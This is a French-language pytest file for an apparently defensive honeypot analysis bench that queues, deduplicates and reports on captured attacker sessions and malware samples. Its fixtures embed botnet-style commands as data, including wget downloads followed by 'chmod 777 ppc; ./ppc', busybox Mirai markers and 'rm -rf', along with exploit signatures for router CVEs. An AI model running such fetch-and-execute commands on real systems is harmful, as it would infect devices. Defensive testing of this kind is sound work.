# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""#4574 : analyseur automatique du banc — mise en file sans geste (échantillons, sessions avec commandes), file
bornée rechargée au fil de l'eau, rattrapage de toutes les attaques archivées, dédoublonnage, routes session /
catalogue, rapports de session, résumés rattachés aux échantillons et aux campagnes, commande banc-rattrapage."""
import copy
import importlib.util
import json
import os
import subprocess
import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from sas_analyse import banc_auto, honeyevent as h, moteur, rattrapage
from secubox_core.auth import require_jwt, require_lecture

PKG = Path(__file__).resolve().parents[1]
_spec = importlib.util.spec_from_file_location("sas_analyse_api_banc_auto", PKG / "api" / "main.py")
main = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(main)

EXEMPLE = json.loads((PKG / "schema" / "banc_rapport.exemple.json").read_text())
S1, S2, S3, S4 = ("20261201T000000Z-" + c * 12 for c in "abcd")
SHA_ELF, SHA_DATA = "e" * 64, "f" * 64
VIEUX = 1_000_000.0
MAINTENANT = VIEUX + 10_000


def session(ident, cmds, src="203.0.113.9"):
    lignes = [{"t": "2026-12-01T00:00:00Z", "session": ident, "type": "debut", "src": src, "decor": "arm6"},
              {"t": "2026-12-01T00:00:01Z", "session": ident, "type": "login", "utilisateur": "root",
               "mot_de_passe": "secret", "accepte": True}]
    lignes += [{"t": "2026-12-01T00:00:02Z", "session": ident, "type": "commande", "commande": c, "reponse": "ok"}
               for c in cmds]
    return "".join(json.dumps(x) + "\n" for x in lignes)


@pytest.fixture
def env(tmp_path, monkeypatch):
    banc = tmp_path / "etat" / "banc"
    for n in ("file", "rapports"):
        (banc / n).mkdir(parents=True)
    sess = tmp_path / "sessions"
    sess.mkdir()
    monkeypatch.setattr(banc_auto, "SESSIONS", sess)
    audit = []

    def auditer(ev, **ch):
        audit.append((ev, ch))

    def ecrire(nom, contenu):
        p = sess / f"{nom}.jsonl"
        p.write_text(contenu)
        os.utime(p, (VIEUX, VIEUX))
    return banc, ecrire, audit, auditer


def alimenter(banc, auditer, ech=None, **conf):
    c = {"banc_auto": True, "banc_auto_en_file": 20, "banc_auto_expiration_h": 48, "banc_auto_fraicheur_h": 0} | conf
    return banc_auto.alimenter(banc, ech or {}, c, auditer, moteur.lire_json, moteur.ecrire_json, MAINTENANT)


def test_passables_elf_et_script_seulement():
    idx = {SHA_ELF: {"type": "elf-mips", "premiere": "2026-12-02"}, SHA_DATA: {"type": "donnees"},
           "a" * 64: {"type": "script", "premiere": "2026-12-01"}}
    assert banc_auto.passables(idx, [SHA_ELF, SHA_DATA, "a" * 64, "b" * 64]) == {SHA_ELF: "2026-12-02",
                                                                                 "a" * 64: "2026-12-01"}


def test_sessions_et_echantillons_mis_en_file_reduits_et_audites(env):
    banc, ecrire, audit, auditer = env
    ecrire(S1, session(S1, ["cd /tmp", "wget http://198.51.100.7/x.arm7"]))
    ecrire(S2, session(S2, []))                                  # sans commande : ignorée
    b = alimenter(banc, auditer, {SHA_ELF: "2026-12-02"})
    assert b["sessions"] == 1 and b["echantillons"] == 1
    assert sorted(os.listdir(banc / "file")) == sorted([SHA_ELF, "s-" + S1])
    reduit = (banc / "sessions" / f"{S1}.jsonl").read_text()
    assert "203.0.113.9" not in reduit and "secret" not in reduit and '"reponse"' not in reduit
    assert [json.loads(x)["type"] for x in reduit.splitlines()] == ["debut", "commande", "commande"]
    assert {e for e, _ in audit} == {"sas_banc_mise_en_file_auto"} and len(audit) == 2
    assert banc_auto.lire_etat(banc, moteur.lire_json)["curseur"] == S2


def test_desactive_rien_en_file(env):
    banc, ecrire, audit, auditer = env
    ecrire(S1, session(S1, ["id"]))
    assert alimenter(banc, auditer, banc_auto=False)["actif"] is False
    assert os.listdir(banc / "file") == [] and audit == []


def test_session_recente_attendue(env, monkeypatch):
    banc, ecrire, audit, auditer = env
    ecrire(S1, session(S1, ["id"]))
    os.utime(banc_auto.SESSIONS / f"{S1}.jsonl", (MAINTENANT - 5, MAINTENANT - 5))
    assert alimenter(banc, auditer)["sessions"] == 0
    assert banc_auto.lire_etat(banc, moteur.lire_json)["curseur"] == ""


def test_scripts_identiques_dedoublonnes(env):
    banc, ecrire, audit, auditer = env
    for s in (S1, S2):
        ecrire(s, session(s, ["enable", "sh", "/bin/busybox MIRAI"]))
    ecrire(S3, session(S3, ["enable", "sh", "/bin/busybox AUTRE"]))
    b = alimenter(banc, auditer)
    assert b["sessions"] == 2 and b["doublons"] == 1
    assert "s-" + S2 not in os.listdir(banc / "file")


def test_file_bornee_rechargee_au_fil_de_l_eau(env):
    """Rattrapage par tranches : jamais plus que banc_auto_en_file en file, la plus ancienne d'abord."""
    banc, ecrire, audit, auditer = env
    for i, s in enumerate((S1, S2, S3, S4)):
        ecrire(s, session(s, [f"echo {i}"]))
    alimenter(banc, auditer, banc_auto_en_file=2)
    assert sorted(os.listdir(banc / "file")) == ["s-" + S1, "s-" + S2]
    assert alimenter(banc, auditer, banc_auto_en_file=2)["sessions"] == 0     # file pleine : rien de plus
    (banc / "file" / ("s-" + S1)).unlink()                                    # le banc a consommé un élément
    b = alimenter(banc, auditer, banc_auto_en_file=2)
    assert b["sessions"] == 1 and "s-" + S3 in os.listdir(banc / "file") and b["restant"] is True


def test_rattrapage_reprend_tout_sauf_les_rapports_recus(env):
    banc, ecrire, audit, auditer = env
    for i, s in enumerate((S1, S2, S3)):
        ecrire(s, session(s, [f"echo {i}"]))
    alimenter(banc, auditer, {SHA_ELF: "x"})
    for n in os.listdir(banc / "file"):                     # tout est passé ; S2 et l'échantillon ont un rapport
        (banc / "file" / n).unlink()
    (banc / "rapports" / f"s-{S2}.json").write_text("{}")
    (banc / "rapports" / f"{SHA_ELF}.json").write_text("{}")
    assert alimenter(banc, auditer, {SHA_ELF: "x"})["sessions"] == 0          # déjà vu : rien sans rattrapage
    (banc / "rattrapage").write_text(json.dumps({"t": "x", "utilisateur": "admin"}))
    b = alimenter(banc, auditer, {SHA_ELF: "x"})
    assert b["rattrapage"] is True and b["sessions"] == 2 and b["echantillons"] == 0 and b["deja_rapportes"] == 2
    assert sorted(os.listdir(banc / "file")) == ["s-" + S1, "s-" + S3]
    assert not (banc / "rattrapage").exists()
    assert ("sas_banc_rattrapage_debut", {"utilisateur": "admin"}) in audit
    assert any(e == "sas_banc_rattrapage_fin" for e, _ in audit)


def test_premier_passage_sans_etat_rattrape_tout(env):
    """Montée de version : aucun auto.json → toutes les sessions archivées, la plus ancienne d'abord."""
    banc, ecrire, audit, auditer = env
    for i, s in enumerate((S4, S1, S3)):
        ecrire(s, session(s, [f"echo {i}"]))
    alimenter(banc, auditer, banc_auto_en_file=1)
    assert os.listdir(banc / "file") == ["s-" + S1]


def test_audit_impossible_rien_en_file(env):
    banc, ecrire, audit, _ = env
    ecrire(S1, session(S1, ["id"]))

    def refuse(*a, **k):
        raise OSError("audit")
    alimenter(banc, refuse, {SHA_ELF: "x"})
    assert os.listdir(banc / "file") == []


def test_expiration_des_elements_automatiques_seulement(env):
    banc, ecrire, audit, auditer = env
    (banc / "sessions").mkdir()
    (banc / "file" / ("s-" + S1)).write_bytes(b"auto")
    (banc / "sessions" / f"{S1}.jsonl").write_text("{}")
    (banc / "file" / SHA_ELF).write_bytes(b"")                    # manuelle : n'expire pas
    for n in os.listdir(banc / "file"):
        os.utime(banc / "file" / n, (VIEUX - 3 * 86400, VIEUX - 3 * 86400))
    assert alimenter(banc, auditer)["expires"] == 1
    assert os.listdir(banc / "file") == [SHA_ELF] and not (banc / "sessions" / f"{S1}.jsonl").exists()


def test_resume_et_agregat():
    assert banc_auto.agreger([None]) is None
    a = banc_auto.agreger([{"issue": "fin", "contacts": 2, "c2": 1, "t": "b"}, {"issue": "fin", "contacts": 1,
                                                                                 "t": "a"}])
    assert a == {"passages": 2, "issues": {"fin": 2}, "contacts": 3, "c2": 1, "dernier": "b"}


# --- API --------------------------------------------------------------------------------------------------------------
def evenement():
    ev = copy.deepcopy(EXEMPLE)
    ev["origine"] = {"format": "banc-zip/1", "empreinte": "d" * 64}
    return h.sceller([ev])[0]


@pytest.fixture
def client(tmp_path, monkeypatch):
    for n in ("ech", "ana", "sites", "etat/banc/file", "etat/banc/rapports", "etat/banc/sessions"):
        (tmp_path / n).mkdir(parents=True)
    (tmp_path / "ech" / f"{SHA_ELF}.zip").write_bytes(b"PK\x03\x04elf")
    (tmp_path / "ech" / "historique.jsonl").write_text(
        json.dumps({"url": "http://198.51.100.7/bins/x.arm7", "sha256": SHA_ELF}) + "\n"
        + json.dumps({"url": "http://198.51.100.7/..y", "sha256": SHA_ELF}) + "\n"
        + json.dumps({"url": "http://198.51.100.7/absent", "sha256": SHA_DATA}) + "\n")
    (tmp_path / "audit.log").touch()
    for k, v in (("ECHANTILLONS", "ech"), ("SITES", "sites"), ("ANALYSE", "ana"), ("ETAT", "etat"),
                 ("AUDIT", "audit.log"), ("CONF", "absent.toml")):
        monkeypatch.setattr(main, k, tmp_path / v)
    main.app.dependency_overrides[require_jwt] = lambda: {"sub": "admin"}
    main.app.dependency_overrides[require_lecture] = lambda: {"sub": "admin"}
    main.app.dependency_overrides[main.require_sas_banc] = lambda: {"sub": "sas-banc"}
    yield TestClient(main.app), tmp_path
    main.app.dependency_overrides.clear()


def mettre_session(tmp, ident=S1):
    (tmp / "etat/banc/file" / f"s-{ident}").write_bytes(b"auto")
    (tmp / "etat/banc/sessions" / f"{ident}.jsonl").write_text(session(ident, ["id"]))


def test_file_typee_et_session_servie_en_file_seulement(client):
    c, tmp = client
    assert c.get(f"/banc/session/{S1}").status_code == 404
    assert c.get("/banc/session/..%2Ffile").status_code in (400, 404)
    mettre_session(tmp)
    assert c.get("/banc/file").json() == {"file": [{"type": "session", "id": S1}]}
    assert c.get(f"/banc/session/{S1}").status_code == 200


def test_catalogue_et_zip_permis_pendant_une_session(client):
    c, tmp = client
    assert c.get("/banc/catalogue").json() == {"catalogue": {"x.arm7": SHA_ELF}}  # connu seulement, sans « .. »
    assert c.get(f"/banc/echantillon/{SHA_ELF}.zip").status_code == 404          # aucune session en file
    mettre_session(tmp)
    assert c.get(f"/banc/echantillon/{SHA_ELF}.zip").content == b"PK\x03\x04elf"


def test_rapport_de_session_avec_resume(client):
    c, tmp = client
    mettre_session(tmp)
    ev = evenement()
    resume = {"contacts": 3, "c2": 1, "catalogue": 1, "sortie_octets": 420, "etapes": 5}
    assert c.post("/banc/rapport", content=json.dumps({"session": S2, "evenement": ev})).status_code == 404
    assert c.post("/banc/rapport", content=json.dumps(
        {"session": S1, "evenement": ev, "resume": {"contacts": -1}})).status_code == 422
    assert c.post("/banc/rapport", content=json.dumps(
        {"session": S1, "evenement": ev, "resume": {"autre": 1}})).status_code == 422
    assert c.post("/banc/rapport", content=json.dumps(
        {"session": S1, "echantillon": SHA_ELF, "evenement": ev})).status_code == 422
    r = c.post("/banc/rapport", content=json.dumps({"session": S1, "evenement": ev, "resume": resume}))
    assert r.status_code == 200
    assert c.get("/banc/file").json() == {"file": []}
    assert not (tmp / "etat/banc/sessions" / f"{S1}.jsonl").exists()
    assert c.get(f"/banc/rapports/s-{S1}").json() == ev
    a = c.get("/banc/auto").json()
    s = a["sessions"][S1]
    assert s["etat"] == "rapport" and s["contacts"] == 3 and s["etapes"] == 5 and s["zip_sha256"] == "d" * 64
    assert '"session": "' + S1 in (tmp / "audit.log").read_text()


def test_campagne_et_echantillon_portent_le_resume(tmp_path, monkeypatch):
    banc = tmp_path / "etat" / "banc"
    (banc / "rapports").mkdir(parents=True)
    ev = evenement()
    (banc / "rapports" / f"s-{S1}.json").write_bytes(h.canonique(ev))
    (banc / "rapports" / f"s-{S1}.resume.json").write_text(json.dumps({"contacts": 2, "c2": 1}))
    (banc / "rapports" / f"{SHA_ELF}.json").write_bytes(h.canonique(ev))
    ana, ech, hote = tmp_path / "ana", tmp_path / "ech", tmp_path / "hote"
    for d in (ana, ech, hote):
        d.mkdir()
    (ana / f"{SHA_ELF}.json").write_text(json.dumps({"sha256": SHA_ELF, "local": {}}))
    (hote / "analyse.json").write_text(json.dumps({
        "sessions": [{"id": S1, "campagne": "c1"}], "campagnes": [{"id": "c1", "sessions": 1}]}))
    for k, v in (("ANALYSE", ana), ("ECHANTILLONS", ech), ("HOTE", hote), ("ETAT", tmp_path / "etat")):
        monkeypatch.setattr(moteur, k, v)
    moteur.suivre_campagnes([])
    r = json.loads((ana / f"{SHA_ELF}.json").read_text())
    assert r["banc"]["etat"] == "rapport" and r["banc"]["issue"] == ev["donnees"]["issue"]
    camp = json.loads((ana / "campagnes.json").read_text())["campagnes"][0]
    assert camp["banc"]["passages"] == 1 and camp["banc"]["contacts"] == 2


# --- commande banc-rattrapage -----------------------------------------------------------------------------------------
def test_ctl_banc_rattrapage_audite(tmp_path):
    (tmp_path / "var/lib/secubox-sas-analyse/banc").mkdir(parents=True)
    env = dict(os.environ, SECUBOX_SAS_ANALYSE_ESSAI=str(tmp_path), PYTHONPATH=str(PKG))
    ctl = [sys.executable, "-c", "import sys,runpy;sys.argv=['ctl']+sys.argv[1:];"
           "runpy.run_path(%r, run_name='__main__')" % str(PKG / "sbin" / "secubox-sas-analysectl")]
    r = subprocess.run(ctl + ["banc-rattrapage"], env=env, capture_output=True, text=True, timeout=30)
    assert r.returncode == 0, r.stderr
    d = json.loads((tmp_path / "var/lib/secubox-sas-analyse/banc/rattrapage").read_text())
    assert d["utilisateur"]
    a = [json.loads(x) for x in (tmp_path / "var/log/secubox/audit.log").read_text().splitlines()]
    assert a[-1]["action"] == "banc-rattrapage" and a[-1]["resultat"] == "demande"
    r = subprocess.run(ctl + ["banc-rattrapage"], env=env, capture_output=True, text=True, timeout=30)
    assert r.returncode == 0 and "déjà" in r.stdout
    r = subprocess.run(ctl + ["banc-rattrapage", "x"], env=env, capture_output=True, text=True, timeout=30)
    assert r.returncode == 2


def test_rattrapage_refuse_sans_dossier(tmp_path):
    with pytest.raises(rattrapage.Refus):
        rattrapage.demander(str(tmp_path))


# --- Sites remontés (#4489) -------------------------------------------------------------------------------------------
def test_sessions_et_echantillons_des_sites_gardent_leur_origine(env, tmp_path):
    banc, ecrire, audit, auditer = env
    sites = tmp_path / "sites"
    (sites / "gk1" / "sessions").mkdir(parents=True)
    p = sites / "gk1" / "sessions" / f"{S1}.jsonl"
    p.write_text(session(S1, ["wget http://198.51.100.7/x.mips"]))
    os.utime(p, (VIEUX, VIEUX))
    b = banc_auto.alimenter(banc, {SHA_ELF: "x"}, {"banc_auto": True, "banc_auto_fraicheur_h": 0}, auditer, moteur.lire_json, moteur.ecrire_json,
                            MAINTENANT, sites=sites, origines={SHA_ELF: "gk1"})
    assert b["sessions"] == 1 and b["echantillons"] == 1
    reduit = (banc / "sessions" / f"{S1}.jsonl").read_text()
    assert json.loads(reduit.splitlines()[0])["site"] == "gk1" and "203.0.113.9" not in reduit
    e = banc_auto.lire_etat(banc, moteur.lire_json)
    assert e["origines"] == {SHA_ELF: "gk1", "s-" + S1: "gk1"} and e["sites"] == {"gk1": [S1]}
    assert all(ch.get("site") == "gk1" for _, ch in audit)
    # Session d'un site arrivée en retard (plus ancienne que la dernière vue) : prise quand même.
    for n in os.listdir(banc / "file"):
        (banc / "file" / n).unlink()
    p0 = sites / "gk1" / "sessions" / f"{S2.replace('20261201', '20261130')}.jsonl"
    p0.write_text(session("x", ["echo tard"]))
    os.utime(p0, (VIEUX, VIEUX))
    b = banc_auto.alimenter(banc, {}, {"banc_auto": True, "banc_auto_fraicheur_h": 0}, auditer, moteur.lire_json, moteur.ecrire_json,
                            MAINTENANT, sites=sites)
    assert b["sessions"] == 1


def test_rapport_d_un_site_porte_le_site(client):
    c, tmp = client
    mettre_session(tmp)
    (tmp / "etat/banc/auto.json").write_text(json.dumps({"origines": {"s-" + S1: "gk1"}}))
    assert c.post("/banc/rapport", content=json.dumps({"session": S1, "evenement": evenement()})).status_code == 200
    assert c.get("/banc/auto").json()["sessions"][S1]["site"] == "gk1"
    assert '"site": "gk1"' in (tmp / "audit.log").read_text()


def test_campagne_rattachee_par_signature_du_script(tmp_path, monkeypatch):
    """Sessions du même robot non rejouées (dédoublonnées) ou sorties de l'index : rattachées au passage du script
    par sa signature, compté une seule fois par campagne (#4574)."""
    banc = tmp_path / "etat" / "banc"
    (banc / "rapports").mkdir(parents=True)
    ev = evenement()
    (banc / "rapports" / f"s-{S1}.json").write_bytes(h.canonique(ev))
    (banc / "rapports" / f"s-{S1}.resume.json").write_text(json.dumps({"contacts": 3, "c2": 2}))
    cmds = ["enable", "sh", "/bin/busybox wget"]
    sig = banc_auto.signature([{"commande": x} for x in cmds])
    (banc / "auto.json").write_text(json.dumps({"signatures": {sig: S1}}))
    ana, ech, hote = tmp_path / "ana", tmp_path / "ech", tmp_path / "hote"
    for d in (ana, ech, hote):
        d.mkdir()
    (hote / "analyse.json").write_text(json.dumps({
        "sessions": [{"id": S2, "campagne": "c1", "commandes": cmds}, {"id": S3, "campagne": "c1", "commandes": cmds},
                     {"id": S4, "campagne": "c1", "commandes": ["autre"]}],
        "campagnes": [{"id": "c1", "sessions": 3}]}))
    for k, v in (("ANALYSE", ana), ("ECHANTILLONS", ech), ("HOTE", hote), ("ETAT", tmp_path / "etat")):
        monkeypatch.setattr(moteur, k, v)
    moteur.suivre_campagnes([])
    camp = json.loads((ana / "campagnes.json").read_text())["campagnes"][0]
    assert camp["banc"]["passages"] == 1 and camp["banc"]["contacts"] == 3 and camp["banc"]["c2"] == 2


def test_attaques_validees_et_agregees():
    ok = [{"proto": "tcp", "port": 37215, "signature": "POST /ctrlt/DeviceUpgrade_1 HTTP/1.1", "flux": 40}]
    assert banc_auto.attaques_valides(ok) == ok
    assert banc_auto.attaques_valides([ok[0] | {"signature": "GET http://1.2.3.4/x"}]) is None
    assert banc_auto.attaques_valides([ok[0] | {"signature": "x\n"}]) is None
    assert banc_auto.attaques_valides([ok[0] | {"autre": 1}]) is None
    assert banc_auto.attaques_valides(ok * 11) is None
    b = banc_auto.agreger([{"t": "a", "attaques": ok}, {"t": "b", "attaques": ok + [ok[0] | {"port": 80, "flux": 5}]}])
    assert b["attaques"][0] == ok[0] | {"flux": 80} and b["attaques"][1]["port"] == 80


def test_signature_ignore_les_marqueurs_aleatoires():
    a = [{"commande": "enable"}, {"commande": "/bin/busybox echo -e '\\x46\\x44\\x50\\x54'"}]
    b = [{"commande": "enable"}, {"commande": "/bin/busybox echo -e '\\x57\\x4a\\x5a\\x59'"}]
    c = [{"commande": "enable"}, {"commande": "/bin/busybox wget http://h/x"}]
    assert banc_auto.signature(a) == banc_auto.signature(b) != banc_auto.signature(c)


# --- couche analyste du banc (sas-banc 0.8.0, sas-analyse 0.1.19) ---------------------------------------------------
AN = {"verdict": "🦠 ver de routeurs : 1 725 cibles/min, 9 exploits, 3 types d'équipements visés", "score": 98,
      "techniques": ["T1190", "T1210", "T1564.001"], "categories": {"routeur": 1100, "passerelle FAI": 430},
      "cves": ["CVE-2017-17215", "CVE-2018-10561"], "kev": 1, "passage": "20261208110009-6876f816",
      "premier": "2026-12-08T11:00:10Z", "dernier": "2026-12-08T11:01:30.123456Z"}


def test_analyse_resume_valide():
    assert banc_auto.analyse_valide(AN) == AN
    assert banc_auto.analyse_valide({"verdict": "💤 rien", "score": 0}) == {"verdict": "💤 rien", "score": 0,
                                                                            "techniques": [], "cves": [], "categories": {}}


@pytest.mark.parametrize("mauvais", [
    {"verdict": "ver vers 198.51.100.7"}, {"verdict": "ver vers 2001:db8::1:2"}, {"verdict": "a\nb"},
    {"verdict": "x" * 161}, {"verdict": ""}, {"verdict": "voir https://nvd.nist.gov/"}, {"verdict": "<b>x</b>"},
    {"score": 101}, {"score": -1}, {"score": True}, {"score": "98"},
    {"techniques": ["T190"]}, {"techniques": ["T1190.1"]}, {"techniques": ["t1190"]}, {"techniques": ["T1190"] * 21},
    {"cves": ["CVE-17-17215"]}, {"cves": ["cve-2017-17215"]}, {"cves": ["CVE-2017-17215 "]},
    {"cves": ["CVE-2017-1"] }, {"cves": ["CVE-2017-17215"] * 21},
    {"categories": {"1.2.3.4": 1}}, {"categories": {"routeur": -1}}, {"categories": {str(i) + "x": 1 for i in range(11)}},
    {"kev": 21}, {"kev": -1}, {"passage": "../x"}, {"premier": "hier"}, {"url": "https://nvd.nist.gov/x"},
])
def test_analyse_resume_refuse(mauvais):
    assert banc_auto.analyse_valide(AN | mauvais) is None


def test_analyse_resume_requis_et_liens_batis_ici():
    assert banc_auto.analyse_valide({"score": 1}) is None and banc_auto.analyse_valide([]) is None
    assert banc_auto.lien_cve("CVE-2017-17215") == "https://nvd.nist.gov/vuln/detail/CVE-2017-17215"
    assert banc_auto.lien_technique("T1564.001") == "https://attack.mitre.org/techniques/T1564/001/"
    assert banc_auto.lien_cve("x/../") is None and banc_auto.lien_technique("T1") is None


def test_rapport_avec_analyse_resume(client):
    c, tmp = client
    mettre_session(tmp)
    ev = evenement()
    mauvais = {"contacts": 3, "analyse_resume": AN | {"verdict": "ver 203.0.113.4"}}
    assert c.post("/banc/rapport", content=json.dumps(
        {"session": S1, "evenement": ev, "resume": mauvais})).status_code == 422
    r = c.post("/banc/rapport", content=json.dumps(
        {"session": S1, "evenement": ev, "resume": {"contacts": 3, "analyse_resume": AN}}))
    assert r.status_code == 200
    s = c.get("/banc/auto").json()["sessions"][S1]
    assert s["analyse"] == AN


def test_campagne_agrege_l_analyse():
    a2 = AN | {"score": 40, "verdict": "🔭 balayage réseau", "techniques": ["T1595"], "cves": [],
               "categories": {"routeur": 5}, "kev": 0, "premier": "2026-12-07T10:00:00Z"}
    b = banc_auto.agreger([{"t": "a", "analyse": AN}, {"t": "b", "analyse": a2}, {"t": "c"}])
    an = b["analyse"]
    assert an["verdict"] == AN["verdict"] and an["score"] == 98 and an["passages_analyses"] == 2
    assert an["techniques"] == ["T1190", "T1210", "T1564.001", "T1595"] and an["kev"] == 1
    assert an["categories"] == {"routeur": 1105, "passerelle FAI": 430} and an["premier"] == "2026-12-07T10:00:00Z"
    assert "analyse" not in banc_auto.agreger([{"t": "a"}])


# --- signature v2 : marqueurs par session en fragments collés (robot « ppc », gk2 09/12) ---------------------------
def ppc(marqueur, url="http://198.51.100.7/ppc"):
    return ["enable", "system", "shell", "sh", f'echo "{marqueur}"', f"wget {url}; chmod 777 ppc; ./ppc",
            f'echo "{marqueur}"']


def cmds(lst):
    return [{"commande": x} for x in lst]


def test_signature_v2_neutralise_les_marqueurs_par_session():
    a, b = cmds(ppc('_d18534""41250__')), cmds(ppc('_d99""7__'))
    c = cmds(ppc('_d18534""41250__', url="http://203.0.113.50/autre"))
    assert banc_auto.signature(a) != banc_auto.signature(b)          # v1 les distinguait : rejeux en série
    assert banc_auto.signature_v2(a) == banc_auto.signature_v2(b) != banc_auto.signature_v2(c)
    assert banc_auto.signature_v2(a).startswith("v2:")
    assert banc_auto.signature_v2(cmds(["echo 1234567"])) == banc_auto.signature_v2(cmds(["echo 98765"]))
    assert banc_auto.signature_v2(cmds(["cat /tmp/deadbeef01"])) == banc_auto.signature_v2(cmds(["cat /tmp/0a1b2c3d4e"]))
    assert banc_auto.signature_v2(cmds(["rm -rf /tmp/x"])) != banc_auto.signature_v2(cmds(["rm -rf /var/x"]))


def test_signature_v1_connue_jamais_remise_en_file(env):
    banc, ecrire, audit, auditer = env
    v1 = banc_auto.signature(cmds(ppc('_d1""2__')))
    (banc / "auto.json").write_text(json.dumps({"signatures": {v1: S4}}))
    ecrire(S1, session(S1, ppc('_d1""2__')))
    b = alimenter(banc, auditer)
    assert b["sessions"] == 0 and b["doublons"] == 1


def test_signature_v2_stockee_et_copies_dedoublonnees(env):
    banc, ecrire, audit, auditer = env
    ecrire(S1, session(S1, ppc('_d18534""41250__')))
    ecrire(S2, session(S2, ppc('_d99""7__')))
    ecrire(S3, session(S3, ppc('_d5""6__', url="http://203.0.113.50/autre")))
    b = alimenter(banc, auditer)
    assert b["sessions"] == 2 and b["doublons"] == 1
    sigs = banc_auto.lire_etat(banc, moteur.lire_json)["signatures"]
    assert all(k.startswith("v2:") for k in sigs) and sigs[banc_auto.signature_v2(cmds(ppc('_x""1__')))] == S1


def test_reliquat_de_copies_purge_de_la_file(env):
    """File remplie avant la v2 : les copies du même script sont retirées (auditées), la première reste, une copie
    d'un script déjà rapporté aussi ; les échantillons ne sont jamais touchés."""
    banc, ecrire, audit, auditer = env
    (banc / "sessions").mkdir()
    for s, m in ((S1, '_a1""2__'), (S2, '_b3""4__'), (S3, '_c5""6__')):
        (banc / "sessions" / f"{s}.jsonl").write_text(session(s, ppc(m)))
        (banc / "file" / f"s-{s}").write_bytes(b"auto")
    (banc / "file" / SHA_ELF).write_bytes(b"auto")
    autre = ppc('_z""9__', url="http://203.0.113.50/autre")
    (banc / "sessions" / f"{S4}.jsonl").write_text(session(S4, autre))
    (banc / "file" / f"s-{S4}").write_bytes(b"auto")
    b = alimenter(banc, auditer)
    assert b["doublons_retires"] == 2
    assert sorted(os.listdir(banc / "file")) == sorted([SHA_ELF, f"s-{S1}", f"s-{S4}"])
    assert not (banc / "sessions" / f"{S2}.jsonl").exists()
    assert [c["cle"] for e, c in audit if e == "sas_banc_doublon_retire"] == [f"s-{S2}", f"s-{S3}"]
    # S1 rapporté, puis une nouvelle copie arrivée en file : retirée aussi
    (banc / "file" / f"s-{S1}").unlink()
    (banc / "rapports" / f"s-{S1}.json").write_text("{}")
    (banc / "sessions" / f"{S2}.jsonl").write_text(session(S2, ppc('_q7""8__')))
    (banc / "file" / f"s-{S2}").write_bytes(b"auto")
    assert alimenter(banc, auditer)["doublons_retires"] == 1
    assert sorted(os.listdir(banc / "file")) == sorted([SHA_ELF, f"s-{S4}"])


def test_campagne_rattachee_par_signature_v2(tmp_path, monkeypatch):
    """Rattachement par v2 : une copie du robot à marqueur différent retrouve le passage enregistré en v2."""
    banc = tmp_path / "etat" / "banc"
    (banc / "rapports").mkdir(parents=True)
    (banc / "rapports" / f"s-{S1}.json").write_bytes(h.canonique(evenement()))
    (banc / "rapports" / f"s-{S1}.resume.json").write_text(json.dumps({"contacts": 5, "c2": 1}))
    sig = banc_auto.signature_v2(cmds(ppc('_d1""2__')))
    (banc / "auto.json").write_text(json.dumps({"signatures": {sig: S1}}))
    ana, ech, hote = tmp_path / "ana", tmp_path / "ech", tmp_path / "hote"
    for d in (ana, ech, hote):
        d.mkdir()
    (hote / "analyse.json").write_text(json.dumps({
        "sessions": [{"id": S2, "campagne": "c1", "commandes": ppc('_d18534""41250__')}],
        "campagnes": [{"id": "c1", "sessions": 1}]}))
    for k, v in (("ANALYSE", ana), ("ECHANTILLONS", ech), ("HOTE", hote), ("ETAT", tmp_path / "etat")):
        monkeypatch.setattr(moteur, k, v)
    moteur.suivre_campagnes([])
    camp = json.loads((ana / "campagnes.json").read_text())["campagnes"][0]
    assert camp["banc"]["passages"] == 1 and camp["banc"]["contacts"] == 5


def test_echantillon_hors_file_ne_garde_que_le_botnet(client):
    """#4713 : un échantillon collecté par le banc lui-même (jamais en file ici) apporte son botnet, rien d'autre."""
    c, tmp = client
    ev = evenement()
    bn = {"cle": "b-0123456789ab", "etat": "vivant", "c2": ["192.0.2.5:443"], "noms": ["c2.example"], "ordres": []}
    assert c.post("/banc/rapport", content=json.dumps({"echantillon": SHA_DATA, "evenement": ev})).status_code == 404
    assert c.post("/banc/rapport", content=json.dumps(
        {"session": S3, "evenement": ev, "resume": {"botnet": bn}})).status_code == 404     # session : jamais hors file
    mauvais = copy.deepcopy(ev)
    mauvais["empreinte"] = "0" * 64
    assert c.post("/banc/rapport", content=json.dumps(
        {"echantillon": SHA_DATA, "evenement": mauvais, "resume": {"botnet": bn}})).status_code == 422
    r = c.post("/banc/rapport", content=json.dumps({"echantillon": SHA_DATA, "evenement": ev, "resume": {"botnet": bn}}))
    assert r.status_code == 200 and r.json()["etat"] == "botnet_seul"
    assert not (tmp / "etat/banc/rapports" / f"{SHA_DATA}.json").exists()
    assert c.get("/botnets").json()["botnets"][0]["etat"] == "vivant"
    assert "sas_banc_rapport_hors_file" in (tmp / "audit.log").read_text()
